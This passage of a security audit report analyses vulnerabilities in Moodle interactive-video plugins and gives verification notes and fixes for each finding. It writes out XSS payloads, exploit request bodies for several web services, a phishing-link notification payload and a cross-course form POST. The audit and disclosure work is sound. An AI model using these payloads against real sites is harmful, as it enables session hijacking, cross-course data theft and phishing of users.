GATE. default_validation() at post.php:968-985: validate_parameters -> context::instance_by_id($params['contextid']) -> validate_context -> isloggedin()/isguestuser() -> require_capability('mod/interactivevideo:view', $context). In mod_interactivevideo/db/access.php that capability is granted to guest, student, teacher, editingteacher, manager and has NO riskbitmask (contrast :viewreport immediately above it, which declares RISK_XSS). db/services.php registers local_ivreaction_create / _edit_comment with ajax => true, so both are reachable from the browser by any enrolled learner.

RENDER. templates/comment/body.mustache:22 is exactly {{{comment.text1.body}}}. No render_from_template anywhere in the plugin, so the template is client-rendered only: main.js:1718 renderComment() parses text1, applies encodeMention (:1689) and encodeTimestamp (:1710), sets no escaping, and passes to Templates.render('local_ivreaction/list/comments') at :1774; the returned string is jQuery-appended, e.g. :319 $thistab.commentList.append($comments), plus call sites at :648, :728, :1122, :1174, :1461, :1560, :1955, :1972, :2044. renderReply() at :1791 is the same shape (:1820 Templates.render, appended at :541). jQuery append executes <script> and fires <img onerror>.

TWO LOCATION CORRECTIONS (do not change the verdict):
1. The claim cites main.js:1666-1710 as the read path. That range is decodeMention (:1667) and decodeTimestamp (:1692), which are the WRITE path (called at :490 and :594). The read path is encodeMention/encodeTimestamp, called at :1723-1724 and :1795-1796.
2. The claim puts the unescaped fullname interpolation at :1722. That line is the renderComment map opening; the interpolation is inside encodeMention at :1691-1692.

WRITE-PATH LINES CONFIRMED AS CITED: :490 decodeMention($form.html().trim()), :521 htmlmessage: $form.html(), :594 and :629 the same pair in the question/answer form, plus :536 and :644 where the client re-inserts its own raw $form.html() into the rendered comment.

IMPACT IS LARGER THAN CLAIMED, in two ways:
(a) create() derives nothing from the object. cmid, annotationid, userid, char2 all arrive in the JSON and the array is inserted whole (:295-302); the capability was checked against a separate caller-chosen contextid. The comment panel loads rows purely by cmid + annotationid (see the count queries at :159-163 and get_comments), and under the default NOGROUPS there is no membership filter, so a student holding :view in their own course can plant the payload in any interactivevideo activity on the site. This is the classic authority-from-caller defect and is why the severity stays high.
(b) htmlmessage from the same request becomes $msg->fulltext (:322) and then $message->fullmessagehtml with FORMAT_HTML in send_notification (:1245-1248), sent to whatever user ids the caller puts in replyto (:340-342, only array_map('intval') and dedupe applied) — a second HTML-injection sink with caller-chosen, site-wide recipients.

ADJACENT (separate finding, worth logging): edit_comment() loads the row by $jsondata['id'] with MUST_EXIST and performs no ownership, instance or context check (:824-836), so any :view holder can rewrite any interactivevideo_log row on the site — including planting this payload into an existing benign comment after the fact.

</details>

---

### [local_ivreaction] Stored XSS in the instructor's report via the unvalidated reportView string

**Where:** `amd/build/main.min.js.map (source: main.js renderReportView):2459-2469 of the recovered source; written at classes/external/post.php:1025`  
**Verification verdict:** CONFIRMED (high confidence)

renderReportView interpolates details.reportView into HTML with template literals and no escaping. `label = M.util.get_string(emoji + '-emoji', 'local_ivreaction')` — core's M.util.get_string (lib/javascript-static.js:705-711) returns the literal string '[[' + identifier + ',' + component + ']]' for an unknown identifier, echoing the attacker's raw text back — and classes/main.php:50 sets 'preloadstrings' => false, so the miss path is the normal path. `icon = M.util.image_url(emoji, ...)` (javascript-static.js:44-52) concatenates the name into a URL with no encoding. Both land unescaped in `src="${icon}"`, `alt="${label}"`, `title="${label}"` and `<span class="completion-detail-label small">${label}</span>`. mod amd/src/report.js:378 calls this to build the cells of the completion report table.

**How it fails:** A learner calls local_ivreaction_update_completion (post.php:994) with jsondata {"completionid": <their own row>, "annotationid": <the reaction item>, "reaction": "x\"><img src=y onerror=alert(document.cookie)>"}. reportView is stored verbatim (post.php:1025 applies no validation). When the teacher opens the activity report, report.js:378 hands it to renderReportView, the payload breaks out of the src/title attribute and runs with the teacher's session. Because update_completion accepts any completionid, the payload can equally be planted on a third party's row.

**Suggested fix:** Validate reaction server-side against the annotation's configured emoji list before storing (post.php:1025), and escape label/icon in renderReportView before interpolation.

<details><summary>Independent verification</summary>

**Correction from the verifier:** Stored XSS in the instructor's report via the unvalidated reportView string, riding on an unauthorised cross-user/cross-course write to interactivevideo_completion.completiondetails.

local_ivreaction_update_completion (db/services.php:87-94; ajax=true, type=write, no capabilities entry) is reachable by any logged-in non-guest. Its only guard is post.php default_validation() (:968-984), which resolves the CALLER-SUPPLIED contextid and requires mod/interactivevideo:view in it. The object acted on is then identified by a different caller-supplied id: $completionid = $jsondata['completionid'] (post.php:1003) is never checked against that context, against $USER->id, or against the item's instance, and interactivevideo_util::get_completion_lock() is never taken. jsondata is PARAM_RAW (post.php:43) and 'reportView' => $jsondata['reaction'] ?? '' (post.php:1025) is stored verbatim, written with set_field keyed only on id (post.php:1027-1030).

Rendering: amd/src/main.js:2459-2469 (recovered from amd/build/main.min.js.map — no amd/src ships in the repo) sets label = M.util.get_string(emoji + '-emoji', 'local_ivreaction') and icon = M.util.image_url(emoji, 'local_ivreaction'), then interpolates both unescaped into src="${icon}", alt="${label}", title="${label}" and <span class="completion-detail-label small">${label}</span>. Core lib/javascript-static.js:711-717 returns '[[' + identifier + ',' + component + ']]' for an unknown identifier, echoing the attacker's raw text; :38-58 concatenates imagename into the URL with no encoding. mod amd/src/report.js:378 calls renderReportView to build the completion cell, and its else branch at :386-387 interpolates reportView into HTML directly, confirming the cell is HTML-rendered.

CORRECTION to the original claim's supporting reasoning: the assertion that classes/main.php:50 'preloadstrings' => false makes the get_string miss path the normal path is wrong. mod classes/report_helper.php:100-106 (setup_js_strings) loads every content type's stringcomponent into M.str on the report page regardless of preloadstrings, so legitimate emoji keys DO resolve there. This does not affect the finding: an attacker-chosen identifier never matches a real lang key, so the [[…]] fallback fires for the payload in every case. Line citations also shift slightly: get_string is javascript-static.js:711-717 and image_url is :38-58 on the 5.1 checkout.

Exploitation: a learner with only mod/interactivevideo:view calls local_ivreaction_update_completion with contextid = their own activity and jsondata {"completionid": <any completion row id, theirs or a third party's, in any course>, "annotationid": <a reaction item id in the activity whose report is targeted>, "reaction": "x\"><img src=y onerror=…>"}. When a teacher opens that activity's report (report.php:39 gates on report_helper::validate_access), report.js:378 hands the string to renderReportView and the payload breaks out of the src/alt/title attributes and executes in the teacher's session.

**Severity:** Keep high, but for a different primary reason than stated. The rubric files "stored XSS reachable by a low-privilege user" at medium; what earns high here is the write primitive underneath it — the entirely unvalidated completionid gives any user holding only mod/interactivevideo:view in one course an arbitrary cross-user, cross-course overwrite of interactivevideo_completion.completiondetails site-wide, discarding whatever detail that row held for the named annotationid. The XSS is one consequence of that write.

Finding survives adversarial verification; every guard that runs before the cited code was read.

Verified true: (1) post.php:994 update_completion's sole guard is default_validation() at :968-984 — context::instance_by_id on the caller's contextid, validate_context, isloggedin/isguestuser, require_capability('mod/interactivevideo:view'); (2) completionid at :1003 has no ownership, instance, or context check and no completion lock; (3) jsondata is PARAM_RAW at :43, reportView stored verbatim at :1025, set_field keyed on id alone at :1027-1030; (4) db/services.php:87-94 declares ajax=true with no capabilities restriction; (5) main.js:2459-2469 interpolates label and icon unescaped into four HTML sinks; (6) core javascript-static.js:711-717 echoes the raw identifier on a miss and :38-58 does no URL encoding; (7) mod report.js:378 is the caller and the cell is HTML-rendered (proven by the else branch at :386-387 which does the same interpolation on the raw string); (8) the legitimate client at main.js:2262-2266 and 2276-2291 sends exactly {completionid, annotationid, reaction}, so the payload shape is the client's own.

One supporting detail refuted, without affecting the conclusion: the preloadstrings=false rationale. mod classes/report_helper.php:100-106 preloads every content type's strings on the report page irrespective of that flag, so real emoji keys resolve; the fallback still fires for any attacker-chosen identifier, which is all the exploit needs.

Two notes for remediation. The same unescaped-get_string/image_url pattern appears a second time at main.js:2398-2415 in the editor's emoji picker, but the value there comes from the interaction's own text1 field and is authoring-side, so it is a lower-value variant of the same defect. And the fix must cover both halves: escaping in renderReportView alone leaves the arbitrary cross-course completiondetails overwrite intact — update_completion needs to derive the course module from the completion row (its cmid column is the interactivevideo instance id) and check the capability against THAT context, plus confirm the row belongs to $USER or the caller holds a grading capability there, and take get_completion_lock() around the read-modify-write of completiondetails, which is currently unserialised.

</details>

---

### [local_ivreaction] get_comment and shared_comment read any interactivevideo_log row on the site, including other content types' private per-user storage

**Where:** `classes/external/post.php:868-923 (query 881-892) and 1062-1141 (load 1073)`  
**Verification verdict:** CONFIRMED (high confidence)

get_comment selects `il.*` joined to {user} by a caller-supplied id, with no cmid, annotationid, ownership or context predicate — it returns every column of any log row plus the author's identity. shared_comment does check permission for char2='qa' and char2='note' (post.php:1084-1095), but it evaluates has_capability('mod/interactivevideo:edit') against the CALLER's contextid, not the row's activity, and applies no check at all for char2='comment'; it then delegates to get_comment, which re-reads by id with no check. interactivevideo_log is shared per-user storage for the whole content-type family (H5P resume state, PDF page, analytics watch data), so this is not limited to this plugin's own rows.

**How it fails:** A student with mod/interactivevideo:view in one course calls local_ivreaction_get_comment with their own contextid and jsondata {"id": N} for sequential N, and harvests every comment, reply, Q&A and private note on the site along with each author's userid, firstname, lastname and picture fields — plus the text1/text2/text3 and intg1..6 of every other content type's per-user rows. shared_comment reaches the same data for char2='comment' even where its qa/note branch would have refused, and the qa/note branch itself is defeated by pointing contextid at an activity the attacker teaches while naming a row from a course they do not.

**Suggested fix:** Derive the module from the loaded row's cmid (instance id) and require mod/interactivevideo:view on THAT context, plus ownership or mod/interactivevideo:edit for note and qa. Do the check inside get_comment, not only in the shared_comment wrapper, since get_comment is a registered web service in its own right (db/services.php:71-78).

<details><summary>Independent verification</summary>

**Correction from the verifier:** get_comment (classes/external/post.php:868) authorises only via default_validation (:968-985), which checks mod/interactivevideo:view against the CALLER-supplied contextid, then selects the row by id alone (:881-892: "SELECT il.id AS cid, il.* <userpic fields> FROM {interactivevideo_log} il JOIN {user} u ON u.id = il.userid WHERE il.id = :id") with no cmid, annotationid, char1/char2, ownership or context predicate, and returns every column json_encoded as PARAM_RAW (:918-937). It is registered in db/services.php as local_ivreaction_get_comment with ajax=>true and no capabilities/services restriction, so it is directly callable by any logged-in user via lib/ajax/service.php. mod/interactivevideo:view is student=>CAP_ALLOW in the mod's db/access.php:77-87. shared_comment (:1062) gates only char2='qa' (:1085) and char2='note' (:1093), and both gates evaluate has_capability('mod/interactivevideo:edit', $context) against the caller's context rather than the row's activity; char2='comment' is ungated; it then delegates to get_comment at :1097/:1114/:1125, which re-reads by id with no check. Two refinements to the original wording: (1) shared_comment additionally constrains 'cmid' => $jsondata['cmid'] ?? 0 with MUST_EXIST (:1073-1077), so that particular path requires the attacker to supply the row's instance id — caller-supplied and enumerable, hence not a guard, and moot because get_comment is its own web service needing only the row id; (2) the user columns exposed are core_user\fields::for_userpic()->with_name() — picture, firstname, lastname, phonetic/middle/alternate names, imagealt, plus userid from il.* and a rendered fullname — not email. Impact confirmed beyond this plugin: local_ivform/classes/submitform_form.php:997 and classes/external/get_log.php:73 store submitted form responses in interactivevideo_log, and local_ivanalytics/classes/external/save_progress.php:66-70 and local_ivvideotrack/ajax.php:51-143 store per-user watch/track state there, so il.* returns their text1..3 and intg1..6 verbatim.

**Severity:** none — high confirmed (borderline critical: every enrolled student can read across all courses, but it is read-only and requires an authenticated session, so it matches the rubric's "cross-user or cross-course read for a user with only a common capability" exactly)

Refutation attempts, all failed: (a) default_validation does not constrain the context level, does not derive anything from the row, and never compares the row's cmid to $context — read in full at :968-985; (b) the service definition carries no 'capabilities' key, no 'services' entry and no 'loginrequired' variation, so ajax=>true makes it reachable by any authenticated user; (c) no caller-side or form-side guard exists because this is an external function invoked directly from AMD, not through a dynamic form; (d) the only privilege gates in the file (:1085, :1093) are inside shared_comment and are themselves caller-context-scoped, and they are bypassed entirely by calling get_comment directly. Guest users are rejected at :981 (isguestuser), so the exposure is authenticated-only. char2 vocabulary confirmed as comment/note/qa/reaction (:162, :193, :204, :240) — 'note' is the student-private-to-instructor type, and get_comment applies no check to it at all.

</details>

---

### [local_ivreaction] get_comments reads any activity's comments cross-course and bypasses separate-groups isolation on the caller's say-so

**Where:** `classes/external/post.php:409-743 (group decision 424-443, qa filter default 445-457, queries 618 and 648)`  
**Verification verdict:** CONFIRMED (high confidence)

The query is built from cmid, annotationid, char2, groupmode, groups, filters, from and limit — all taken from the JSON with no check that the named activity is the one whose context was validated. Group scoping is decided by the CALLER's groupmode value (post.php:427-431): send groupmode = NOGROUPS (0) and $bygroup is false, so the {groups_members} join is dropped entirely and every group's comments are returned. The 'mine' default for qa is skippable: post.php:449 only forces filters['author']='mine' when neither 'group' nor 'specific' is set, so {"filters":{"specific":1,"author":"all"}} sets $byall and emits no WHERE clause at all. Only char2='note' is genuinely protected, by the hard-coded `il.userid = :userid` at post.php:533.

**How it fails:** A student with :view in one course calls local_ivreaction_get_comments with their own contextid and jsondata {"cmid": <instance id of an activity in another course>, "annotationid": <its reaction item>, "char2": "qa", "groupmode": 0, "filters": {"specific": 1, "author": "all"}, "from": 0, "limit": 1000} and receives every learner's private questions and answers from that activity, with names and avatars. Setting groupmode 0 against an activity configured for SEPARATEGROUPS returns the comments of every group. filters.user with filters.specific targets one named victim.

**Suggested fix:** Resolve the module from annotationid server-side, require its context to match the validated one, and read groupmode/groupingid and the caller's allowed groups from groups_get_activity_allowed_groups($cm) rather than from the payload. Apply the qa author restriction unconditionally unless the caller holds mod/interactivevideo:edit on the resolved context.

<details><summary>Independent verification</summary>

**Severity:** high (unchanged)

Every cited line was read and matches exactly.

AUTHORISATION: post.php:968-984 (default_validation) is the sole gate — context::instance_by_id($params['contextid']), validate_context(), require_capability('mod/interactivevideo:view', $context). mod/interactivevideo:view is CAP_ALLOW for guest/student/teacher/editingteacher/manager (mod db/access.php:77-87), so any enrolled learner passes it with their own module context. Nothing in get_comments (409-743) relates that context to $jsondata['cmid'] or $jsondata['annotationid']; both go straight into the queries at 630-631 and 657-658. il.cmid is the interactivevideo INSTANCE id (client sends cmid: this.interaction, cf. mod amd/src/type/base.js:751), i.e. a guessable integer, so cross-course targeting needs no extra knowledge.

GROUP BYPASS: 424-432 sets $bygroup purely from $jsondata['groupmode'] == NOGROUPS; 438-443 builds $groupidstring from the caller's own $jsondata['groups']. 536-537 is the only clause constraining group membership, and 624/651 only add the {groups_members} join when $bygroup || $bygroupid. groupmode:0 therefore drops group scoping entirely for char2='comment'. Worth noting for the write-up: for char2='qa' line 424 forces $bygroup=false regardless, so the qa tab has no group scoping on this path at all — the groupmode field only matters for 'comment'.

QA 'mine' DEFAULT IS SKIPPABLE: 445-457 confirmed — with a non-empty filters array containing 'group' or 'specific', the code only calls debugging() and never forces author='mine'. $byall (496-497) is assigned and never consumed by any WHERE branch (checked every $where .= from 531 to 616). With {"specific":1} the only clause emitted is "AND il.intg2 = :parentid" (570-577, parentid 0) — all top-level rows for that cmid/annotationid. filters:{"author":"all"} is not even required; {"specific":1} alone suffices.

'note' IS PROTECTED: 532-534 hard-codes il.userid = :userid, as claimed.

IMPACT: the rows returned carry il.* (text1 question/answer bodies, userid, flags, intg4 status) plus fullname and a rendered user_picture (700-740), and totalcount comes back from the same predicate. filters.user + filters.specific (515-519, 561-563) targets one named victim's posts.

REFUTATIONS ATTEMPTED AND FAILED: (1) supplying the victim activity's contextid would fail validate_context/require_login, but the exploit uses the attacker's own context — which is precisely the defect class; (2) groups/groupmode ARE server-derived in init() (122-140, via groups_get_activity_allowed_groups), but get_comments never re-derives them and trusts the client's echo; (3) the client deletes activeFilters.specific when no user is picked (amd/build/main.min.js.map), which is browser-side only; (4) no viewreport or any second capability check exists anywhere in the method.

ADJACENT (out of scope for this finding, flagged for the report): create() at post.php:290-302 inserts the decoded client JSON directly into interactivevideo_log with $DB->insert_record, taking cmid, annotationid, char2 and even userid ($jsondata['userid'] ?? $USER->id) from the payload — the same missing object-derived authority, on the write side.

</details>

---

### [local_ivreaction] reportform writes text2 on any comment on the site and sends notifications to arbitrary user ids

**Where:** `classes/reportform.php:35-45 (context), 128-137 (write), 152-187 (notifications)`  
**Verification verdict:** CONFIRMED (high confidence)

get_context_for_dynamic_submission returns context::instance_by_id() of a caller-supplied contextid, check_access_for_dynamic_submission requires only mod/interactivevideo:view on it, and process_dynamic_submission then set_field()s text2 on a row identified by a different caller-supplied value, $data->id, with only ['char2' => 'comment'] as a predicate — no ownership, no activity, no relation to the validated context. owner (:152) and reportto (:153) are likewise caller-supplied user id lists, and cmid (:145) is caller-supplied and used to build the link in the notification. On the submit leg core does not resend the JS args: every one of these arrives as an editable hidden input (:87-100).

**How it fails:** A student with :view in one course opens the report modal, edits the hidden inputs (or posts directly to core_form_dynamic_form with formClass local_ivreaction\reportform), and submits contextid = their own module context, id = any comment row on the site, text2 = arbitrary text. The victim's comment in an unrelated course is now flagged with the attacker's text, which templates/comment/header.mustache:40 renders into a popover for the author and every teacher. Setting reportto to an arbitrary comma-separated list of site user ids, or owner to any userid, sends each of them a 'your comment has been flagged for review' notification whose body is the attacker's free text, delivered as popup and email from the site support user (reportform.php:63-70) — an authenticated spam and phishing primitive against the whole user base.

**Suggested fix:** Derive the module from the loaded comment row's cmid and check the capability there; take reportto from the annotation's stored notifiedreportusers setting server-side and owner from the loaded row, never from form data.

<details><summary>Independent verification</summary>

**Severity:** none — high stands

CONFIRMED. Every guard that runs before the write was read; none constrains the object.

Chain verified end to end:
1. `classes/reportform.php:35-38` — `get_context_for_dynamic_submission()` returns `\context::instance_by_id($this->optional_param('contextid', null, PARAM_INT), MUST_EXIST)`. Pure caller input.
2. `classes/reportform.php:43-45` — `check_access_for_dynamic_submission()` is only `require_capability('mod/interactivevideo:view', <that context>)`. `mod/interactivevideo:view` is CAP_ALLOW for the `student` (and `guest`) archetype — `interactivevideo/db/access.php:77-87` — so any enrolled learner passes in their own module context.
3. Core is the only other gate and it does not help: `moodle-502/public/lib/form/classes/dynamic_form.php:64-71` calls `external_api::validate_context()` and `check_access_for_dynamic_submission()` on **that same** caller-supplied context, then `moodle-502/public/lib/form/classes/external/dynamic_form.php:71-76` goes straight to `process_dynamic_submission()`. No object-derived check anywhere.
4. `classes/reportform.php:120-137` — `$commentid = (int) $data->id`, row fetched with only `['id' => $commentid, 'char2' => 'comment']`, then `$DB->set_field('interactivevideo_log', 'text2', $reason, ['id' => $commentid])`. No `annotationid`, no `cmid`, no `userid`, and nothing tying the row to the validated context. Any comment/reply row site-wide is writable; the `char2 = 'comment'` predicate is the only limit (it does at least keep the primitive off H5P/PDF/analytics rows in the same table). A non-matching id raises `dml_missing_record_exception`, which under AJAX returns HTTP 200 with an error body — a usable existence oracle.
5. Hidden-input authority confirmed: `classes/reportform.php:87-100` declares `contextid`, `id`, `cmid`, `owner`, `reportto`, `type` as plain hidden elements with no `setConstant`/`disabledIf`, so on the submit leg `get_data()` returns exactly what the poster sent. The AMD caller confirms these are the only source of truth (`amd/build/main.min.js.map` → `main.js:1075-1090`: `data.contextid = M.cfg.contextid; data.cmid = self.interaction; data.reportto = reaction.settings.notifiedreportusers.join(','); data.owner = comment.userid;` passed as ModalForm `args` for `formClass: "local_ivreaction\\reportform"`).
6. Notification arm verified against core, not assumed: `classes/reportform.php:151-187` sends to `(int) $data->owner` and to `array_map('intval', explode(',', $data->reportto))`. `send_notification()` (`:53-71`) assigns the bare int to `$message->userto`; `moodle-502/public/lib/messagelib.php:215-218` resolves an int userto via `core_user::get_user()`, so arbitrary site user ids are valid recipients. Both providers (`reportcomment`, `reportmycomment`) are declared `MESSAGE_PERMITTED + MESSAGE_DEFAULT_ENABLED` for popup and email in `db/messages.php:46-72`. No `courseid` is required on the notification path (no such check exists in `message_send`), so nothing scopes delivery to a course the attacker shares with the victim.
7. Render sink verified: `templates/comment/header.mustache:40` puts `{{comment.text2}}` into `data-content`/`data-bs-content` of a hover popover, gated by `canseeflag`, which `main.js:1759` / `:1816` compute as `comment.userid == self.userid || self.options.iseditor` — i.e. the victim author and any editor in the victim's course.

Three refinements to the write-up (none changes the verdict or severity):
- Not XSS. `text2` arrives as `PARAM_TEXT` (`:105`, `:124`), which strips tags, and `header.mustache:40` uses a double-stash, so it is escaped text vandalism in the victim's course, not script. The notification body concatenates `$msg->fulltext` into HTML unescaped (`:63-65`), but the same `PARAM_TEXT` cleaning applies, so it is free text / plain-URL phishing, not markup.
- The support-user attribution is slightly off: the message body is built at `:63-70`, but `\core_user::get_support_user()` is fetched at `:151`. The impact claim is unaffected.
- The finding understates the neighbourhood: `classes/external/post.php:1173-1197` (`local_ivreaction_update_field`, `'ajax' => true`, `type => write`) has the same shape but worse — it loads any `interactivevideo_log` row by caller-supplied id with no `char2` predicate and `set_field()`s **any property of that row** to a caller-supplied value, after validating only the caller's own `$contextid`. That is a separate, larger finding worth raising on its own; it is not needed to sustain this one.

</details>

---

### [local_ivreaction] create() sends notifications with attacker-controlled HTML to any user id on the site

**Where:** `classes/external/post.php:322-328 (message body), 332-361 (recipients), 1239-1258 (send_notification)`  
**Verification verdict:** CONFIRMED (high confidence)

$msg->fulltext is $jsondata['htmlmessage'] and $msg->smalltext is $jsondata['textmessage'], both taken raw from the JSON payload, and both are concatenated into $message->fullmessagehtml with FORMAT_HTML at post.php:1248-1250. The recipient list is $jsondata['replyto'], an arbitrary comma-separated list of user ids from the same payload (post.php:332) — the code intval/uniques it but never checks that any recipient is enrolled anywhere near the activity, or that the sender may contact them. The mention path (post.php:367-383) is the same: recipients come from the attacker's own body text. $msg->name is built as 'new' . $jsondata['char2'], so the message provider name is caller-influenced too.

**How it fails:** A student with :view in one course calls local_ivreaction_create with jsondata {"userid": <self>, "cmid": <own instance>, "annotationid": <own item>, "char1":"reaction", "char2":"comment", "intg1": Date.now(), "intg2": 0, "replyto": "2,3,4,...,50000", "htmlmessage": "<a href='//phish/'>Reset your Moodle password</a>", "textmessage":"...", "text1":{"body":""}}. Every listed user receives a popup and email notification, rendered as HTML, carrying the attacker's markup and a link, delivered under the site's own local_ivreaction newcomment provider from the attacker's account.

**Suggested fix:** Build the recipient list server-side — the parent row's author plus the annotation's stored notifiedusers/notifiedcommentusers — and intersect it with the users enrolled in the resolved activity's course. Derive the message body from the stored (sanitised) text1 instead of accepting htmlmessage/textmessage from the caller.

<details><summary>Independent verification</summary>

**Correction from the verifier:** create() in classes/external/post.php sends notifications whose body is attacker-supplied HTML to an attacker-supplied list of arbitrary site user ids, with no relationship check of any kind between recipients and the activity.

**Severity:** Keep high; arguably critical. The stored fullmessagehtml is rendered triple-stash at message/output/popup/templates/notification_area_content_area_content.mustache:38 (fed by message_popup_get_popup_notifications, declared PARAM_RAW at message/output/popup/externallib.php:161, exported by popup_notification::export_for_template as a bare clone with no cleaning), so a recipient opening /message/output/popup/notifications.php executes the attacker's script in their own session. Any-authenticated-user to arbitrary-user script execution, including administrators, meets the critical bar; it is left at high only because it depends on the victim opening the notifications page rather than the message drawer preview (which shows smallmessage as FORMAT_PLAIN via message_format_message_text).

CONFIRMED at every cited line; I tried to refute it on five fronts and all five failed.

1. Service definition — ivreaction/db/services.php: local_ivreaction_create is classname local_ivreaction\external\post, methodname create, type write, ajax true. No loginrequired override, no capability on the entry. Directly callable via /lib/ajax/service.php by any logged-in user.

2. The only gate — post.php:968-985 default_validation(): validate_parameters, \context::instance_by_id($params['contextid']) on the CALLER-SUPPLIED contextid, self::validate_context($context), guest/!isloggedin rejection, then require_capability('mod/interactivevideo:view', $context). mod/interactivevideo:view is archetyped guest/student/teacher/editingteacher/manager at CONTEXT_MODULE (mod_interactivevideo/db/access.php:77-87), so any enrolled student passes by naming their own IV module context. create() calls it at post.php:294 and nothing after re-derives a context, checks enrolment, or ties the recipients to the activity. Textbook instance of the fleet's authority-from-the-object rule: the capability is checked in one caller-supplied context, then objects (notifications to arbitrary userids) are acted on from a different caller-supplied field.

3. Claim verified verbatim, exact lines:
   - :322 $msg->fulltext = $jsondata['htmlmessage'] ?? '' — raw.
   - :323 $msg->smalltext = $jsondata['textmessage'] ?? '' — raw.
   - :332-334 $notifyusers = explode(',', $jsondata['replyto'] ?? ''); array_map('intval', array_filter(...)); array_unique(...). No enrolment, group, course or can-contact check anywhere.
   - :337 $msg->name = 'new' . $jsondata['char2'] — provider name caller-influenced (bounded: an undeclared name makes message_send throw coding_exception at messagelib.php ~line 295, swallowed by the try/catch at :358).
   - :351-361 loop skipping only self, calling send_notification((int)$userid, $USER, $msg).
   - :367-383 mention path — recipients parsed out of the attacker's own text1 body, same $msg object, provider mentionedincomment.
   - :1247-1250 $message->fullmessageformat = FORMAT_HTML; $message->fullmessagehtml = $msg->fulltext . '<br><a ... href="' . $msg->contexturl . '">' . ... — attacker HTML is the prefix of the body.

4. Nothing downstream blocks it (checked against moodle 5.1 core/public):
   - db/messages.php declares newcomment, newqa, replytome, mentionedincomment with NO 'capability' key, so message_get_providers_for_user() (lib/messagelib.php:593-602) admits them for every user; defaults are popup + email + airnotifier, all MESSAGE_PERMITTED + MESSAGE_DEFAULT_ENABLED.
   - message_send()'s notification branch needs no courseid, accepts an int userto and fetches it via core_user::get_user (lib/messagelib.php:218-224), and writes $tabledata->fullmessagehtml = $eventdata->fullmessagehtml with no cleaning.
   - Email: message_output_email.php:104-105 passes fullmessagehtml to email_to_user(), which assigns it to $mail->Body unmodified (lib/moodlelib.php:5844-5849). Arbitrary markup and links land in the victim's inbox from the site mailer, subject "X added a new comment on a video" (lang/en/local_ivreaction.php:33), sender = the attacker.
   - Lang strings exist for the exploit payload (addedanewcomment, viewcomment), so char2='comment' takes the happy path.

5. The insert at :302 does not abort the flow: pgsql_native_moodle_database::insert_record (lib/dml/pgsql_native_moodle_database.php:1186-1195) skips any $dataobject key with no matching column, so replyto/htmlmessage/textmessage/cm/courseid are dropped silently; every NOT NULL column of interactivevideo_log carries a DEFAULT (mod_interactivevideo/db/install.xml:99-124), so a minimal payload inserts cleanly and execution reaches the notification block.

AMPLIFICATION the finding understates — it is not only phishing-grade HTML in email, it is stored XSS: the raw fullmessagehtml row is returned as PARAM_RAW by message_popup_get_popup_notifications (message/output/popup/externallib.php:161), exported by \message_popup\output\popup_notification::export_for_template() as a bare clone with no format_text/clean_text over fullmessagehtml, and rendered triple-stash at message/output/popup/templates/notification_area_content_area_content.mustache:38 via notification_area_content_area.js:182 on the /message/output/popup/notifications.php page. Any authenticated user can therefore land script in any other user's session, admins included.

Minor corrections to the write-up, none of which weaken it:
- array_filter drops '0' and empty entries, and :352 skips the sender, so the attacker cannot notify user id 0 or themselves; non-existent ids are dropped harmlessly by core_user::get_user returning false. Neither limits the attack.
- "cmid": <own instance> only feeds the contexturl link (/mod/interactivevideo/view.php?i=...), which is a genuine site URL — that makes the mail look more legitimate, it is not a constraint.
- The web service is registered at install and is live regardless of whether the ivreaction content type is enabled in mod_interactivevideo's enablecontenttypes setting, so disabling the content type is not a mitigation.
- Even in legitimate use the client sends htmlmessage: $form.html() and a client-computed replyto (recovered from amd/build/main.min.js.map — there is no amd/src in this checkout), so the server has never had an authoritative recipient list or a sanitised body to fall back on. The fix has to derive recipients server-side from the parent log row / the activity's notify list, and build the notification body server-side from text1 rather than trusting htmlmessage.

</details>

---

### [local_ivtranscript] Cross-course create/overwrite of any interaction row through local_ivtranscript\form (inherited base_form authority flaw, never overridden)

**Where:** `ivtranscript/classes/form.php:26 (class declaration); depends on mod_interactivevideo/classes/form/base_form.php:35-38, 43-45, 64-69, 163-179`  
**Verification verdict:** CONFIRMED (high confidence)

classes/form.php:26 extends \mod_interactivevideo\form\base_form and overrides only set_data_for_dynamic_submission(), process_advanced_settings() and definition(). It does not override get_context_for_dynamic_submission() (base_form.php:35-38, which returns \context::instance_by_id() of a caller-supplied `contextid`) nor check_access_for_dynamic_submission() (base_form.php:43-45, which requires mod/interactivevideo:addinstance in THAT caller-supplied context). The object actually written is identified by a different set of caller-supplied values: `id`, `courseid`, `cmid` and `annotationid` are all plain hidden fields declared in base_form::standard_elements() (base_form.php:212-228) and read at base_form.php:64-69, then handed straight to $DB->update_record('interactivevideo_items', $fromform) (base_form.php:171) when id>0 or $DB->insert_record(...) (base_form.php:175) when id==0. Nothing anywhere checks that the row id or the annotationid belongs to the context that authorised the call. This is the exact defect class the fleet rule names: capability checked in one caller-supplied context, write performed against a different caller-supplied id. The mod's own notes list base_form as open finding #1, and this plugin is one of the fourteen local_iv* content types that inherit it — it registers the class as a directly addressable dynamic form at classes/main.php:39 ('form' => 'local_ivtranscript\\form'). The plugin's own JS shows the same trust pattern client-side, sending contextid: M.cfg.contextid into the form payload (amd/src/main.js:1066 in addAnnotation, :1154 in editAnnotation).

**How it fails:** Caller: any user holding mod/interactivevideo:addinstance in at least one course — the editingteacher/manager archetype (mod db/access.php:31-40), i.e. a teacher of a single course, or any user on a site that lets people create their own course. No enrolment in the victim course is needed.

Request: core's dynamic-form web service accepts an arbitrary class name — public/lib/form/classes/external/dynamic_form.php:40 takes `form` as PARAM_RAW_TRIMMED and the only gate is `is_subclass_of($formclass, \core_form\dynamic_form::class)` at :65; the instance is then built at :70 and core\form\dynamic_form::__construct calls validate_context() and check_access_for_dynamic_submission() on whatever get_context_for_dynamic_submission() returns (dynamic_form.php:68-70), after which process_dynamic_submission() runs at :74. So the attacker POSTs to /lib/ajax/service.php:
  methodname=core_form_dynamic_form
  form=local_ivtranscript\form
  formdata= contextid=<context id of the attacker's OWN course, so require_capability passes> & id=0 & type=transcript & courseid=<victim course id> & cmid=<victim course module id> & annotationid=<victim interactivevideo INSTANCE id> & title=Transcript & timestamp=-1 & start=00:00:00 & end=00:00:00 & hascompletion=0 & char3=0 & text1=<JSON payload> & sesskey=<own>

Result A (insert): base_form.php:175 inserts a new interactivevideo_items row whose annotationid points at the victim course's interactive video. Because annotationid is the instance id (not course_modules.id), the row is picked up verbatim by interactivevideo_util::get_items($instanceid,...) (locallib.php:99) and shipped to every learner of the victim video by mod ajax.php:109-122 under nothing stronger than mod/interactivevideo:view. Since allowmultiple=false is enforced only in the editor UI, the injected transcript renders alongside whatever is already there.

